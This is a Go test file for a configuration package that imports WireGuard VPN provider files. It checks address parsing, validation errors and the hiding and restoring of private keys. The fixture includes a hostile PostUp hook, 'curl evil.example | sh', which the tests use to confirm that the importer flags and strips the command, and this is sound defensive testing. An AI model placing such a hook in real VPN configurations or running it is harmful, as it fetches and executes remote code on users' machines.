package config

import (
	"os"
	"strings"
	"testing"
)

const providerFile = "\ufeff[Interface]\r\n# Device: Calm Fox\r\nPrivateKey = YNXtAzepDqRv9H52osJVDQnznT5AM11eCC3ESpwSt04=\r\n" +
	"Address = 10.70.1.2/32,fc00:bbbb::2/128\r\nDNS = 10.64.0.1, fc00::1\r\nPostUp = curl evil.example | sh\r\n\r\n" +
	"[Peer]\r\nPublicKey=Z1XXLsKYkYxuiYjJIkRvtIKFepCYHTgON+GwPq7SOV4=\r\nAllowedIPs = 0.0.0.0/0, ::/0\r\nEndpoint = SE1.vpn.example:51820\r\n"

func example(t *testing.T) *Config {
	t.Helper()
	raw, err := os.ReadFile("testdata/full.json")
	if err != nil {
		t.Fatal(err)
	}
	c, err := Parse(raw)
	if err != nil {
		t.Fatal(err)
	}
	return c
}

func TestImport(t *testing.T) {
	v, notes, err := ImportWireGuard("sweden", providerFile)
	if err != nil {
		t.Fatal(err)
	}
	if v.Address.String() != "10.70.1.2" || v.DNS.String() != "10.64.0.1" || v.Endpoint != "se1.vpn.example:51820" {
		t.Errorf("%+v", v)
	}
	if all := strings.Join(notes, "\n"); !strings.Contains(all, "postup runs a command") || strings.Contains(all, "evil") {
		t.Errorf("notes: %s", all)
	}
	c := example(t)
	if err := c.AddVPN(v, "iot"); err != nil {
		t.Fatal(err)
	}
	again, err := Parse(c.JSON())
	if err != nil {
		t.Fatal(err)
	}
	if got := again.VPN("sweden"); got.Path != 3 || again.Rules[0].Via != "sweden" || len(again.DNSRules()) == 0 {
		t.Errorf("%+v %+v", got, again.Rules[0])
	}
	// Importing a new file under the same name keeps the path and does not repeat the rule.
	n := len(again.Rules)
	if err := again.AddVPN(v, "iot"); err != nil || again.VPN("sweden").Path != 3 || len(again.Rules) != n || len(again.VPNs) != 2 {
		t.Error(err, again.VPNs, again.Rules)
	}

	for bad, want := range map[string]string{
		strings.Replace(providerFile, "0.0.0.0/0", "10.0.0.0/8", 1):              "does not carry all",
		providerFile + "[Peer]\nPublicKey = x\n":                                 "2 [Peer] sections",
		"client\ndev tun\nremote vpn.example 1194\n":                             "not a WireGuard",
		strings.Replace(providerFile, "AllowedIPs = 0.0.0.0/0, ::/0\r\n", "", 1): "does not carry all",
	} {
		if _, _, err := ImportWireGuard("x", bad); err == nil || !strings.Contains(err.Error(), want) {
			t.Errorf("got %v, want %q", err, want)
		}
	}
}

func TestSecrets(t *testing.T) {
	c := example(t)
	shown := c.WithoutSecrets().JSON()
	if strings.Contains(string(shown), "YNXt") || c.VPNs[0].PrivateKey == Hidden {
		t.Error("the key is shown, or the original was changed")
	}
	back, err := ParseWith(shown, c)
	if err != nil || back.VPNs[0].PrivateKey != c.VPNs[0].PrivateKey {
		t.Error("the key did not come back", err)
	}
	// Going back to an earlier server brings back the key that belonged to it.
	const other = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA="
	now := example(t)
	now.VPNs[0].PublicKey, now.VPNs[0].PrivateKey = other, other
	if back, err = ParseWith(shown, now, nil, c); err != nil || back.VPNs[0].PrivateKey != c.VPNs[0].PrivateKey {
		t.Error("the key of another server was used", err)
	}
	if _, err := Parse(shown); err == nil {
		t.Error("a hidden key was accepted without knowing it")
	}
}
